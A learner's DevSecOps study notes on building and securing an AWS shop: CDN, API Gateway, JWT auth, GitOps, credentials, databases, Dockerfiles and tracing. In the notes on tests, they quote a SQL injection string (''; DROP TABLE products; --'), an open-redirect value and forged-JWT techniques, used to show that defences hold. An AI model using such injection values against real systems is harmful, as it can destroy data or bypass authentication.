# Learning Notes

Concepts taught so far, written from Oggy's point of view as the example user, plus the misconceptions that were corrected. When resuming, a new session should **build on these and not re-teach them from scratch**, unless Oggy asks.

Sessions so far: 2026-11-28 → 29 (Lessons 1, 1b–1e, the checkpoint and its review, and Lessons 2a–2c, 3).

---

## 1. Big picture
- **DevOps:** automate everything from code to production. **DevSecOps:** put security in every step, and **shift left** (catch problems early, when they're cheap to fix).
- **Defense in depth:** every layer stops a different problem, and no layer trusts the others completely. Example chain: WAF → gateway authorizer → the service checks the JWT again → NetworkPolicy → DB permissions.
- **Limit the blast radius:** assume an attacker *will* get in. Design so getting in gets them as little as possible, for as short a time as possible.

## 2. CDN (CloudFront)
- A CDN is a global network of edge servers that keep copies of content close to users. It's a **reverse proxy**, so there are **two separate connections**:
  - **viewer leg:** browser ↔ CloudFront.
  - **origin leg:** CloudFront ↔ origin. CloudFront builds a *new* request here and can add headers.
- **Distribution, origin, behavior** (path → origin + cache rules), **cache hit/miss, TTL, invalidation**.
- **What to cache:** things that are the same for everyone (JS, CSS, images). **Never** per-user data like `/api/*`.
- **The SPA build:** `npm run build` produces one tiny `index.html` plus hashed `/assets/*.js|css`. Each file is fetched and cached separately.
  - Hashed names enable **cache busting**: assets are cached for 1 year (`immutable`), and `index.html` uses `no-cache`.
  - Upload assets first and `index.html` **last**. Don't delete old assets straight away.
- **Private S3 + OAC** instead of S3 static website hosting (which requires a public bucket and HTTP only).
- **SPA deep links** like `/orders/991`: a CloudFront Function rewrites extension-less paths to `/index.html`. **Not** distribution-wide error pages, because those would also rewrite API errors.
- **Shared service, many customers:** the **hostname** identifies the customer, not the IP.
  - **SNI** in the TLS handshake (readable on the network) plus the `Host` header select *our* distribution.
  - In API Gateway, the **API ID** in the hostname selects our API. The **stage** and **path** then select the method.

## 3. API Gateway (REST)
- **The single front door.** It does routing, authentication, authorization, rate limiting, quotas, validation, CORS, logging and stages, **once**, instead of each service doing them.
- **Types:** REST (ours: most features), HTTP (cheaper, fewer features), WebSocket.
- **Building blocks:** REST API → Resource → Method → Integration. Then Stage + **Deployment**: changes aren't live until deployed.
- **Authorizers:**
  - **Cognito:** validates the JWT and checks scopes (needs an *access* token).
  - **Lambda:** custom logic, for us the admin group. Its result is cached, e.g. for 300 seconds.
  - **IAM:** for AWS-to-AWS calls.
  - **One authorizer per method.**
- **Throttling** is a token bucket:
  > Example: rate 5/s, burst 10. Send 15 at once and 10 succeed, 5 get 429.
  - Limits apply at account, stage/method, and usage plan (per client) level. The WAF rate rule is per IP.
- **API key = client identification for usage plans. It is NOT authentication.** It never expires and says nothing about the user.
- **Status codes:**

  | Code | Meaning |
  |---|---|
  | 400 | failed validation |
  | 401 | not authenticated ("who are you?") |
  | 403 | forbidden ("you're not allowed"), or WAF blocked, **or an unknown route** ("Missing Authentication Token") |
  | 429 | throttled |
  | 502 | bad backend response |
  | 504 | backend too slow (29-second timeout) |

- **VPC link v2:** a private tunnel to the **internal** ALB. REST APIs support ALBs directly (since November 2025).
- **CORS:** not needed when the frontend and the API share the same CloudFront hostname (same origin). We send no CORS headers.

## 4. Authentication, OIDC, JWT
- **Authentication** = who you are (fails with **401**). **Authorization** = what you may do (fails with **403**). Hotel analogy: checking your ID at the front desk vs which rooms your keycard opens.
- **OAuth2** gives access tokens. **OIDC** adds identity (ID tokens). **Cognito** is our OIDC provider, and **users live in Cognito, not in our DB**. We only store their `sub`.
- **A JWT** is `header.payload.signature`. It's **signed, not encrypted**: anyone can read it, nobody can change it. It's verified using public keys from the JWKS URL.
- **JWT vs session:**
  - A session ID is **looked up** on the server.
  - A JWT is **self-contained and stateless**: the server verifies the signature and expiry, with no lookup.
- **Login flow:** Authorization Code + **PKCE**. The frontend is a public client with no secret, because a browser can't keep one.

## 5. Edge protection & origin cloaking
- **API Gateway's public endpoint has no security group.** Security groups exist only on things *inside the VPC* (ALB, nodes, RDS). Public AWS services are protected by **identity and secrets** instead.
- **Allowing CloudFront IPs doesn't work**, because they're shared by all CloudFront customers. An attacker can point their own distribution at our API.
- **Origin cloaking:** CloudFront adds a secret `X-Origin-Verify` header on the **origin leg**, and **WAF** blocks requests without it.
  - Users never know the secret, because it's only on the origin leg.
  - CloudFront overwrites any forged copy of the header.
  - The gateway replaces it with a dummy value before forwarding to the services.
  - WAF logs redact it.
- **If it leaks, it's a minor incident.** JWT auth, the authorizers, WAF rules, throttling and the private network all still hold. Detect it (API Gateway request count > CloudFront's, or requests missing `Via`/`X-Amz-Cf-Id`), then rotate.
- **3-step rotation:**
  1. WAF accepts old **or** new.
  2. Switch CloudFront to the new value and wait for it to deploy.
  3. Remove the old value from WAF.

  The same pattern works for any secret rotation.
- **Realistic leak paths are our own mistakes:** headers echoed back by a service, error pages, logs, Git, Terraform state. Attackers almost never break TLS.
- **OAC** (an AWS-signed request) supports S3, Lambda function URLs, MediaStore and MediaPackage, but not API Gateway. That's why the API needs the header approach.

## 6. Kubernetes basics (in this project)
- Pod, Deployment, Service, Ingress/TargetGroupBinding, Namespace, spot nodes.
- **NetworkPolicy** is a firewall between pods. Example: only orders may call payments.
- **Pod Security "restricted":** no root, no privilege escalation, read-only filesystem.

## 7. IaC (Terraform)
- Plan → apply; **state** (in S3, with native locking); modules; **drift**; never click-ops.
- **Bootstrap problem:** the first apply runs from the laptop (state bucket, OIDC provider, CI roles). After that, CI does it.

## 8. CI, CD, GitOps
- **CI** turns **code into an image** (GitHub Actions watches the app repo). **CD/GitOps** turns **config into running state** (Argo CD watches the GitOps repo).
  - The **image tag commit** in the GitOps repo is the bridge between them.
  - If CI fails, no new tag is committed, so nothing gets deployed.
- Argo CD polls Git about every 3 minutes (a webhook makes it instant).
  - **Auto-sync** deploys automatically. Manual mode shows OutOfSync and waits.
  - The rollout strategy comes from the Deployment.
- **Pull vs push:** Argo CD inside the cluster *pulls*, so **CI has no cluster credentials**.
  - Real example: the 2025 compromise of the `tj-actions/changed-files` GitHub Action leaked CI secrets. With GitOps there's no kubeconfig to leak.
  - Kyverno (signed images only) and branch protection guard the remaining path.
- **Rollback:** `git revert` the tag commit. **Don't** use `kubectl rollout undo` or Argo CD's rollback button, because self-heal puts the Git version straight back.
- **Self-heal** undoes manual edits. **Prune** removes things deleted from Git.

## 9. Credentials
- **The best credential is the one that doesn't exist.** Use identities (short-lived, automatic) instead of stored secrets.
- **No long-lived AWS keys anywhere:**

  | Who | How they get AWS access |
  |---|---|
  | Oggy | SSO |
  | CI | GitHub OIDC (1 hour) |
  | Pods | Pod Identity |
  | Apps → DB | 15-minute RDS IAM tokens |
  | Image signing | Cosign keyless (no key) |

- **Real secrets** live in Secrets Manager. ESO syncs them into Kubernetes Secrets, mounted as files. **Git holds pointers, not values.**
- **A Kubernetes Secret is base64, i.e. encoding, not encryption.** We protect it with KMS envelope encryption and RBAC.
- **An attacker inside a pod CAN get that pod's credentials**, since they're running as the app. The protection is that those credentials are **short-lived, narrowly scoped, network-bound and audited**.
- **GitHub OIDC trust** is pinned to the repo plus a branch or environment. Separate plan (read-only) and apply (needs approval) roles.
- **Terraform state can contain secrets**, so the state bucket is treated as a secret itself.
- **Never put secrets in:** Git (history is forever), image layers (`COPY .env` followed by `RUN rm` still leaks it), CI logs, ConfigMaps, the frontend bundle.

## 10. Database & migrations
- **One RDS instance → databases `products` and `orders` → schema `public` → tables.** Analogy: building → apartments → rooms → furniture.
- **Database per service:** no cross-database queries are possible in Postgres; services talk through APIs.
  - The instance's CPU, memory, connections, failures and backups are **shared** (the noisy-neighbour effect).
  - Production would move to separate instances. Our *logical* design is already production-grade.
- **Who creates what:**

  | Level | Created by |
  |---|---|
  | Server | Terraform |
  | Databases and users | db-bootstrap Job (master password, used nowhere else) |
  | Tables | Flyway migration Job (`<svc>_owner`) |

  The app runs as `<svc>_app`, with **no DDL** (no CREATE/ALTER/DROP).
- **Argo CD doesn't manage RDS.** It only runs the migration **Job**, which is a pod that connects to RDS over the network, and it handles the **ordering** (PreSync → then the rollout).
  - Migrations run inside the cluster because RDS is private.
  - CI must not hold DB credentials.
  - The schema and code ship in the same commit.
- **Flyway:** versioned SQL files, the `flyway_schema_history` table, checksums (editing an applied file fails), forward-only.
- **expand → migrate → contract** for breaking changes, so old and new pods can run side by side during a rollout. **Squawk** lints migrations in PRs.
- If a migration fails, the deploy stops and the old pods keep serving.
- Money is stored as integer cents. `CHECK` constraints add another layer of validation.

## 11. Pipeline tools: what each catches
- Gitleaks: secrets.
- Semgrep, CodeQL: SAST (insecure code).
- Trivy, OSV-Scanner, Dependency Review: SCA (vulnerable dependencies), plus Trivy's image, IaC and secret scanning.
- Checkov, TFLint: IaC.
- Hadolint: Dockerfiles.
- kubeconform, Kubescape: Kubernetes YAML.
- actionlint, zizmor: workflow security.
- Squawk: migrations.
- Syft: SBOM.
- Cosign: signatures.
- SLSA provenance: build record.
- Kyverno: admission enforcement.
- ZAP: DAST (dynamic testing of the running app).
- Scorecard: repo hygiene.
- Dependabot: dependency updates.

**Trivy:** it lists packages and versions, then matches them against vulnerability databases. **CVE** = a vulnerability's ID; **CVSS** = its severity.

**Gate on Critical/High *with a fix available* (`--ignore-unfixed`).** Unfixed CVEs go through report → assess → mitigate (WAF rule, config) → `.trivyignore` with a reason and expiry.
> Example: Log4Shell had no patch for its first hours. Teams survived it with mitigations.

## 12. Installing tools safely (P0.1, 2026-11-29)
- **Your laptop is part of the supply chain.** The tools on it (terraform, kubectl, aws) hold your credentials and change your infrastructure. A tampered `terraform` binary could steal your SSO session.
- **Checksum (SHA-256)** = a fingerprint of a file's exact bytes. Change one bit and the hash is completely different. It proves "this is the same file", **not** who made it.
- **Signature (PGP, cosign)** = proves **who** published the file, using their private key. You trust the key by checking its **fingerprint** against an official source (e.g. AWS's docs).
- **Pinning the hash in our script** (not reading it from the download site each time): if the site or release is compromised later, the attacker's file won't match the hash we recorded. It's the same idea as pinning GitHub Actions by SHA. Upgrades become a reviewed PR (version + hash change).
  > Real example: in March 2026 attackers published a malicious Trivy release (v0.69.4) and force-pushed most `trivy-action` version tags to malicious code. Anyone pinned to a hash or a known-good SHA was unaffected.
- **"Trust on first use":** someone has to verify once (signature or official checksum) and record the hash. After that, every install is checked against that record.
- **No sudo** for user tools (`~/.local/bin`): least privilege. An installer that runs as root can change anything on the machine.
- **Version skew:** kubectl is supported within **±1 minor version** of the cluster's API server. 1.37 works with clusters on 1.36–1.38.
- **Docker group = root equivalent:** anyone in the `docker` group can start a container that mounts `/` from the host. Fine on a personal laptop; on shared servers it's a real risk (rootless Docker exists for that).

## 13. End-to-end deployment flow (overview, 2026-11-29)
- **First-time order:** Terraform bootstrap → Terraform staging (writes `infra-outputs.yaml` to the GitOps repo) → `bootstrap-argocd.sh` (the only time a human installs into the cluster) → Argo CD installs everything else from Git.
- **Sync waves** order that install: platform (ESO, LB controller, Kyverno) → secrets + db-bootstrap → apps. Kyverno must be watching *before* any app pod arrives.
- **Two delivery paths:** the services go Git → Argo CD → EKS. The frontend is static files, so CI uploads them to S3 (assets first, `index.html` last).
- **Each change:** migration PreSync Job → Kyverno admission → PSA → rolling update gated by `/readyz` → TargetGroupBinding registers the new pod IPs in the ALB target group.
- **Image tag = Git SHA** (`sha-1a2b3c4`), so any running pod can be traced back to its exact commit.

## 14. Git & GitHub setup (P0.2, 2026-11-29)
- **Every commit permanently records an author name and email.** In a public repo anyone can read them with `git log`. So commits use the GitHub **noreply** address (`<id>+<user>@users.noreply.github.com`), and GitHub is set to block pushes that would expose the real email.
- **`.gitignore` is the first guard** against committing secrets (`.env`, `*.tfvars`, state, kubeconfig). It's a convenience, not a control: `git add -f` bypasses it. That's why Gitleaks (pre-commit + CI) and push protection back it up.
- **`gh auth login`** gives the terminal a token that acts as Oggy on GitHub, stored in the system keyring. It's a long-lived credential for a human on their own machine; revoke it in GitHub settings if it ever leaks.

## 15. Pre-commit hooks (P0.5, 2026-11-29)
- **A Git hook** is a script Git runs at a fixed moment. The `pre-commit` hook runs *before* a commit is created. If it fails, **there is no commit**, so a secret never enters history.
- **The pre-commit framework** reads `.pre-commit-config.yaml`: a list of hook repos, each pinned to a revision. It builds each hook in its own isolated environment once and caches it (`~/.cache/pre-commit`). `pre-commit install` wires it into `.git/hooks/`, once per clone.
- **Pin `rev:` to a commit SHA** (`# frozen: v8.30.1`), not a tag. Tags can be moved (see the Trivy incident). `pre-commit autoupdate --freeze` upgrades and re-pins.
- **Hooks check staged changes**, not the whole repo. `pre-commit run --all-files` checks everything (after adding a hook).
- **Fixer hooks** (end-of-file, trailing whitespace) edit the file and fail the commit. `git add` the fixed file and commit again.
- **It's local and skippable** (`git commit --no-verify`). That's why it's layer 1 of 3 for secrets: pre-commit (laptop) → GitHub push protection (on by default for new public repos) → Gitleaks in CI.

## 16. The API contract (P1.1, 2026-11-29)
- **`api/openapi.yaml`** describes every public route: path, method, who may call it, request and response shapes, error codes. **Contract-first:** it's written before the code, and everything else is checked against it (tests, frontend, API Gateway's models and validators, ZAP's API scan).
- **`api/internal.yaml`** holds the routes that exist only inside the cluster (`/internal/charge`, `/healthz`, `/readyz`, `/metrics`). They're kept apart so ZAP and the gateway never even see them.
- Design choices worth knowing for later phases:
  - Prices come from products, **never from the client** (otherwise Oggy could send `priceCents: 1`).
  - `Idempotency-Key` (a UUID per order) makes a retried `POST /orders` safe: same key → same result, so a double click never charges twice.
  - Someone else's order returns **404, not 403**, so the API doesn't reveal which order IDs exist.
  - `additionalProperties: false` rejects unexpected fields (e.g. a client sending `"status": "paid"`).
  - `/healthz` = "process alive" (liveness, never checks dependencies); `/readyz` = "can serve traffic" (readiness, checks DB/Redis). Kubernetes and the ALB use them differently.
  - Every response carries `X-Request-Id`, and every error uses one `Error` shape that includes it.

## 17. The payments service and its Dockerfile (P1.2 + P1.9, 2026-11-29)
- **Graceful shutdown:** on SIGTERM the service (1) reports *not ready* so traffic stops arriving, (2) waits a few seconds for that to propagate, (3) finishes in-flight requests, then exits 0. Without it, every deploy drops requests mid-flight.
- **Fail fast on bad config:** a typo like `PAYMENTS_FAILURE_RATE=2` stops the service at startup with a clear message (a crash loop you notice), instead of odd behaviour later.
- **Idempotent without state:** the charge ID is derived from the order ID, so a retry gets the same answer from any replica.
- **Multi-stage build:** stage 1 has the full Go toolchain (~800 MB) and builds the binary. Stage 2 copies **only the binary** into a tiny runtime image. The compiler, source code and caches never ship.
- **Layer caching:** copy `go.mod`/`go.sum` and download dependencies *before* copying the code, so code edits rebuild in seconds.
- **Distroless:** no shell, no package manager, no `curl`. An attacker who gets code execution has no tools to work with, and there are far fewer packages to have CVEs. Trade-off: you can't `docker exec … sh` into it to debug.
- **Pin base images by digest** (`@sha256:…`). A tag like `:nonroot` can be re-pointed to a different image tomorrow; a digest can't. Same idea as pinning Actions by SHA.
- **`USER 65532:65532`, numeric:** Kubernetes `runAsNonRoot` can only verify a number, not a name like `nonroot`.
- **`.dockerignore` as an allowlist** (`*` then `!` the needed files): nothing unexpected (`.env`, notes, keys) can end up in the build context or a layer.
- **Exec form** (`ENTRYPOINT ["/payments"]`, JSON array): the binary is PID 1 and receives SIGTERM directly. Shell form (`ENTRYPOINT /payments`) would need a shell, which distroless doesn't have, and would swallow the signal.
- **Go vs Node vs Python images (same steps, different tool names):** copy the lock file first (`go.mod`+`go.sum` / `package*.json` / `requirements.txt`), install dependencies (`go mod download` / `npm ci` / `pip install`), copy the code, start. The one real difference: Go **compiles** to a single static binary, so the runtime image needs nothing else. Node and Python need the interpreter + installed packages + source code at runtime.
- **What's inside the Go binary `/payments`** (one 9.5 MB file at the image root): our non-test `.go` files, every dependency (the Prometheus client and its 8 sub-dependencies, the equivalent of `node_modules`), the parts of the standard library we use (`net/http`, `encoding/json` …) and the Go runtime (garbage collector, scheduler: the part `node`/`python` would provide). It also records each dependency's version and hash (`go version -m /payments`), which is how Trivy's `gobinary` scan finds vulnerable dependencies without any source code. Not inside: test files, the source text, debug symbols (`-s -w`), the compiler.
- **What's in `distroless/static`** (2.3 MB, 6 Debian packages, all data and no programs): `ca-certificates` (needed for outbound HTTPS, otherwise `x509: certificate signed by unknown authority`), `tzdata`, `base-files` (`/etc/os-release`, lets Trivy identify the OS), `netbase`, `media-types`, plus `/etc/passwd` with `nonroot` 65532 and `/tmp`. No libc, no shell. Payments even runs in empty `scratch`; distroless is the safe default for 2.3 MB.
- **A static Go binary runs on any Linux machine** (tested: Ubuntu host, `scratch`, Alpine) if (1) the **CPU architecture** matches (ours is x86-64; ARM/Graviton gives `exec format error`, so you'd build `GOARCH=arm64` or a multi-arch image. Our EKS nodes are all x86-64), (2) it's Linux, (3) the env vars/files the app reads exist. That's why 9 of the 11 tools from P0.1 (kubectl, terraform, helm, kind, argocd, gh, yq, trivy, cosign) were a single downloaded file.
- **`go.mod` vs `go.sum`:** `go.mod` = what we depend on, at **exact** versions (Go has no `^` ranges, so it doubles as the version lock; `// indirect` = a dependency of a dependency). `go.sum` = a SHA-256 fingerprint (`h1:`) per module version, plus one for each module's own `go.mod`. Node equivalent: the `integrity` hashes in `package-lock.json`; Python: `--hash=sha256:` in `requirements.txt`. Example: a re-tagged malicious `xxhash v2.3.0` → `go mod verify` reports `checksum mismatch` and the build fails. First-time downloads are also checked against the public log sum.golang.org. Never hand-edit; `go get`/`go mod tidy` update both; both are committed and copied into the build.
- **How `.dockerignore` is read:** for each file, every line is checked top to bottom and the **last matching line wins**. `*` excludes everything, `!` lines make exceptions, a later line can exclude again (`*_test.go`). Tested: 15 files in the folder (including a fake `.env`) → only 7 reach Docker. It must sit at the **root of the build context** (the `.` in `docker build .`, here `services/payments/`); a `.dockerignore` anywhere else is ignored, and `COPY go.mod` looks in the context too.
- **`go build -o /out/payments .`:** `.` is the input (all Go files in this folder; the compiler finds `func main()` itself, so no entry file is named), `-o` is the output **file**.

## 18. The products service skeleton (P1.3 steps 0–1, 2026-11-29)
- **Same behaviour, different language:** products (Node/Fastify) has exactly what payments has: fail-fast config, JSON logs with the same field names, request ID, one `Error` shape, `/healthz` `/readyz` `/metrics` with the same metric names, the three-step graceful shutdown, a `healthcheck` subcommand. One dashboard and one runbook then work for every service.
- **`.npmrc ignore-scripts=true`:** npm packages can run code at install time (`postinstall`). That's how npm worms spread (Shai-Hulud, 2025): one hijacked package runs on every machine that installs it. Blocking install scripts closes that route; `npm test`/`npm start` still work. `save-exact=true` writes `1.2.3`, not `^1.2.3`.
- **`package-lock.json` = Node's `go.sum`** (exact versions + `integrity` hashes). `npm install` changes it (on the laptop); `npm ci` only follows it and fails if it doesn't match `package.json` (in Docker and CI).
- **Framework defaults can contradict your contract. Test them.** Fastify by default silently *removes* unknown fields and *converts* `"100"` → `100`. Our contract says reject both. Fixed with Ajv `removeAdditional: false`, `coerceTypes: false`, and a test for each. It also parses `text/plain` by default; removed, so non-JSON gets 415.
- **Listen on `0.0.0.0` in containers.** Fastify defaults to `localhost`, which inside a container means "only from inside this container": `docker run -p 8080:8080` would connect to nothing. (Go's `:8080` already means all interfaces.)
- **Error messages to the caller are fixed strings;** the details (stack, SQL, values) go only to the log, tagged with the request ID. A test proves a crash containing `password=…` never reaches the response body.

## 19. Products + Postgres: roles, migrations, queries (P1.3 step 2 + P1.7, 2026-11-29)
- **Three roles, tested for real** (`test/db.test.js` asks Postgres itself): `products_app` can `SELECT/INSERT/UPDATE` and gets **permission denied (42501)** for `DROP TABLE`, `DELETE`, `TRUNCATE`, `CREATE`, `ALTER`. `orders_app` can't even connect to the products database. So an attacker who takes over the products pod still can't drop the table: the protection is the **identity**, not the pod.
- **`bootstrap.sql` is a psql script** (`\gexec`, `\if`, `\connect`), because `CREATE DATABASE` can't run inside a SQL block. Idempotent ("create only if missing"), and it **fails loudly** on a typo (`auth_mode=IAM`) or a missing password instead of carrying on. `iam` mode gives roles `rds_iam` and **removes passwords entirely**.
- **Default privileges:** "every table `products_owner` creates later is automatically readable/writable by `products_app`", so migrations don't need GRANTs. Side effect caught: that included Flyway's own history table, so `afterMigrate.sql` revokes it (the app must never rewrite which migrations ran).
- **Flyway:** `V1__…sql`, `V2__…sql` run once each, in order, recorded with a checksum in `flyway_schema_history`. Edit a file that already ran → Flyway refuses. Changes = a new file (forward-only).
- **Parameterized queries (`$1`):** the SQL text and the values travel separately, so `'; DROP TABLE products; --` is just a search term (tested). Also escape `%` and `_` in `LIKE` searches, otherwise searching "%" matches everything.
- **Sorting depends on collation:** `ORDER BY name` used the OS locale (en_US ignores spaces/hyphens), which can differ between the local container, RDS and OS upgrades. Fixed with `lower(name) COLLATE "C"`: byte order, identical everywhere. The test caught it.
- **node-postgres returns `bigint` as a string** (JS numbers lose precision past 2^53). Converted with `Number()`, safe because a `CHECK` caps prices at 100,000,000.
- **Secrets as files:** `DB_PASSWORD_FILE` (a mounted secret) is preferred over `DB_PASSWORD`. Environment variables show up in `docker inspect`, `/proc/<pid>/environ` and child processes. Both set → error, so it's never unclear which wins.
- **Readiness checks the database; liveness never does.** Postgres down → `/readyz` 503 (traffic stops), `/healthz` 200 (no pointless restarts). The check has a 1 s timeout so a hung database doesn't hang the probe.
- **Version check matters:** Postgres 19 is out, but RDS has it only in a preview environment, so we use 18 locally to match what AWS will run.

## 20. Cache and tokens in products (P1.3 steps 3–5, 2026-11-29)
- **Cache-aside:** read the cache; on a miss read the database and store the answer (60 s TTL). Writes **delete** the cached entry so changes show at once; the TTL is the safety net for the rare race (a read that started just before the write re-caches old data for at most 60 s). Never cache "not found". `X-Cache: HIT/MISS/BYPASS` lets you see it.
- **A cache must fail open.** Redis down or slow → reads go to Postgres, the outage is logged once (not on every reconnect), and `/readyz` stays green, because the service still works. Two client settings make that true: `disableOfflineQueue` (otherwise commands *wait* for Redis to come back and every request hangs) and a 200 ms command timeout.
- **Correction to an earlier note:** "`/readyz` checks DB/Redis" → readiness checks only **hard** dependencies (Postgres). An optional one (the cache) must not take pods out of rotation.
- **Fewer packages = less to patch:** `@redis/client` instead of `redis` (which also installs 4 modules we don't use).
- **The service re-checks the JWT** behind the gateway (defence in depth): RS256 signature via the JWKS, `iss`, `exp`, `token_use: access` (an ID token is not an API credential), `client_id` (access tokens have no `aud`). Tests forge tokens the classic ways (`alg: none`, HS256 with a guessable secret, another key with the same key ID, another issuer, expired) and all get 401.
- **401 vs 403 vs 503:** 401 = "who are you?" (log in again). 403 = "I know you, but no" (logging in won't help). 503 = "I can't check right now" (the IdP is unreachable: not the caller's fault, so not 401).
- **Order matters in a request pipeline:** Fastify validates the body *before* `preHandler`, so auth there let strangers see validation details. Auth moved to `onRequest` (before the body is read). A test caught it.
- **Partner API keys are not authentication.** The gateway uses the key only to pick the usage plan (rate/quota); the client-credentials **token** proves who the partner is, and the service checks its scope.


## 21. The orders service (P1.4, 2026-11-30)
- **Idempotency, end to end:** the client sends a fresh UUID per new order in `Idempotency-Key` and the **same** key on a retry. The server stores key + a fingerprint (SHA-256) of the body. Same key + same body → the stored answer (`Idempotent-Replayed: true`), no second charge. Same key + different body → 409. Keys are **per customer**, so nobody can replay someone else's order by guessing a key.
- **Race-safe by the database, not by code:** the order is saved as `pending` *before* charging, and `UNIQUE (user_sub, idempotency_key)` decides who wins if two retries arrive together (tested: 8 simultaneous → exactly 1 order). Checking "does it exist?" in code first is not enough on its own: two requests can both see "no".
- **Never trust the client with prices.** The body has only product IDs and quantities (unknown fields rejected); prices come from products. Name and price are copied into the order, so later catalog changes don't rewrite history.
- **Failure is part of the design:** declined → 402, too slow → 504, broken → 502, and the order is kept each time with a status the customer can see. The Phase 1 demo is exactly this: payments slowed to 5 s, orders gives up at 3 s with 504 and the request ID.
- **Python packaging with uv:** `pyproject.toml` (what we want) + `uv.lock` (exact versions + hashes of all 33 packages) = Python's `package.json` + `package-lock.json`. uv also installs the pinned Python (3.15.2) itself.
- **Check a new package before installing it:** Starlette asked for `httpx2`. Typo-squats look exactly like that, so the check was: who publishes it (httpx's author, `github.com/pydantic/httpx2`), does Starlette's own code import it (yes). Then we switched the whole service to it, so there's one HTTP library to patch, not two.
- **Framework defaults, again:** stock uvicorn re-raises SIGTERM after shutting down (exit 143, and any code after it never runs). FastAPI publishes `/docs` and `/openapi.json` and answers validation errors with its own 422 format. All three changed to match our contract and the other services. Tests prove each.
- **Read what tools tell you:** pytest was set to treat warnings as errors, which surfaced the httpx deprecation and PyJWT's refusal to create HMAC keys shorter than 32 bytes (a safety feature).


## 22. Shared behaviour: tracing, IAM DB auth, TLS (P1.5, 2026-11-30)
- **A trace is one request's journey; a span is one timed step in it.** Each service starts a *server* span for the request it receives and *client* spans for the calls it makes. The `traceparent` header (W3C standard: `00-<trace id>-<parent span id>-01`) carries the trace ID to the next service, so orders → products and orders → payments become ONE trace. Proven in Tempo: the slow-payments request showed orders 3018 ms ⊃ orders' call to payments 3011 ms ⊃ payments' own span 3002 ms, next to products' 1 ms (a Redis hit, no database).
- **Logs ↔ traces:** every log line carries `trace_id` (and `span_id`), so Grafana can jump from a log line to its trace. The request ID is also a span attribute, so Tempo can find a trace from the ID a user reports.
- **Record the query, not the data:** spans hold the SQL text with placeholders (`WHERE id = $1`), never the values (customer IDs, emails). Telemetry is also data that can leak.
- **Don't trace probes:** `/healthz` and friends run every few seconds; tracing them would bury real traffic.
- **Tests caught three silent failures:** (1) OpenTelemetry JS 3.x processors take `{ exporter }`; the 2.x call creates a processor with no exporter: no error, simply no traces. (2) The exporter read `process.env` itself, not our config: now the URL is passed explicitly. (3) A "doesn't hang" test passed even with bug (1), so it was replaced by one that proves spans arrive at a stand-in collector. A test that can't fail proves nothing.
- **IAM database auth:** no password exists. The token is a URL **signed locally** with the pod's temporary AWS credentials (`…?Action=connect&DBUser=orders_app&X-Amz-Expires=900&X-Amz-Signature=…`), valid 15 minutes, for one user on one host. It's made per **new connection**, because pooled connections outlive 15 minutes (an open connection stays valid after its token expires).
- **TLS verify-full = two checks:** the certificate is signed by a CA we trust (the RDS bundle) AND it's for the host we asked for. Tested against a TLS Postgres: right CA + `localhost` → TLSv1.3; wrong CA → refused; right CA but `127.0.0.1` (the certificate says `localhost`) → refused. The hostname check is what stops someone with a valid certificate for a *different* server.
- **Make unsafe combinations impossible:** `iam` without TLS, or with a leftover password, is a startup error, not a warning.
- **New dependencies bring their dependencies' bugs:** adding tracing to payments pulled in gRPC, which pulled in `golang.org/x/net` 0.59.0 with 2 High CVEs. Trivy on the image caught it (the image grew 20.7 → 28.6 MB too). Fix in Go: require the patched version yourself (`go get golang.org/x/net@v0.63.0`); Go uses the highest version anyone in the tree asks for. This is exactly what Dependabot (P2.4) automates and what the Trivy gate in `main.yml` would have blocked.


## 23. The frontend (P1.6, 2026-11-30)
- **PKCE in one sentence:** the app sends the login page a *hash* of a random secret, and later proves it started the login by sending the secret itself; a stolen `?code=` from the URL is useless without that secret, which never left the tab. That's how a public app (no client secret possible: anyone can read its JavaScript) logs in safely.
- **Runtime config (`/config.json`) vs build-time:** one build runs everywhere, like one Docker image; only the config file differs per environment. Nothing in it is secret.
- **The UI hides, the API decides:** the Admin page is hidden for non-admins, but that's convenience. The services check the token and the group themselves (a 403 otherwise).
- **Idempotency from the browser's side:** no answer → retry with the SAME key (safe, never charges twice); a real answer (paid/declined/failed) → that order exists, a new try uses a NEW key. The checkout screen follows exactly this, and says so to the user.
- **CSP-friendly by construction:** no inline `<script>`, no `style=""`, no `dangerouslySetInnerHTML`. React escapes text, so a product named `<script>…` is shown, never run (tested).
- **No open redirect:** after login the app only goes back to a path on this site (`//evil.test` → `/`).
- **Dependencies that ship vs dependencies that build:** 136 packages to build and test, only 5 in the browser bundle. The browser ones are the ones that face attackers.


## 24. Dockerfiles for Node, Python and the frontend (P1.9, 2026-11-30)
- **Exec form vs shell form:** `ENTRYPOINT ["/nodejs/bin/node", "src/server.js"]` (a JSON array) is handed to the kernel as-is (`execve`): no shell, your app is PID 1 and receives `SIGTERM` directly. `ENTRYPOINT node src/server.js` (plain text) becomes `/bin/sh -c "node src/server.js"`: it needs a shell (distroless has none) and `sh` becomes PID 1 and doesn't pass the stop signal on. `CMD` and anything after the image name in `docker run` are **appended** to ENTRYPOINT, so `docker run shop/orders healthcheck` runs `… healthcheck`.
- **HEALTHCHECK without curl:** distroless has no curl, so each service has its own `healthcheck` subcommand that calls `/healthz`. Without a HEALTHCHECK, compose's `condition: service_healthy` refuses to start anything that waits on the service (seen in review).
- **Allowlist `.dockerignore`:** start with `*` (ignore everything), then `!src/`, `!package.json`… Last matching line wins. Without it, `COPY . .` copied `.env` and `node_modules` into the image (seen in review).
- **Pick the runtime by what's in it:** `python:3.15-slim` = shell + pip + apt (59 High/Critical); distroless cc + a standalone Python = no shell, no pip (0 fixable). distroless/python3 was rejected because it's Python 3.13, not the 3.15 we test.
- **Trivy triage, two questions:** is there a fix (`fixed` vs `fix_deferred`)? Is it reachable (node bundles its own OpenSSL, so the system libssl CVE isn't used)? Unfixable + unreachable = document it, don't panic. Fixable = upgrade.
- **File capabilities:** `cap_net_bind_service=p` (permitted only) vs `=ep` (also effective). Caddy's is `=p`, so it still starts with all capabilities dropped and `no-new-privileges`.
- **Numeric `USER 65532`:** Kubernetes' `runAsNonRoot` can only verify a number; a name like `nonroot` can't be checked without reading the image's `/etc/passwd`.


## 25. The local stack: docker-compose (P1.8, 2026-12-01)
- **Compose vs Kubernetes:** compose = the whole shop with one command on a laptop, started in the right order. Kubernetes (Phase 3) does the same job for real clusters. Oggy's own summary, and right.
- **Start order with `depends_on` conditions:** `service_started` (just running), `service_healthy` (its HEALTHCHECK passes), `service_completed_successfully` (a one-shot job exited 0). Chain here: postgres healthy → db-bootstrap exits 0 → flyway-products / flyway-orders exit 0 → products / orders start.
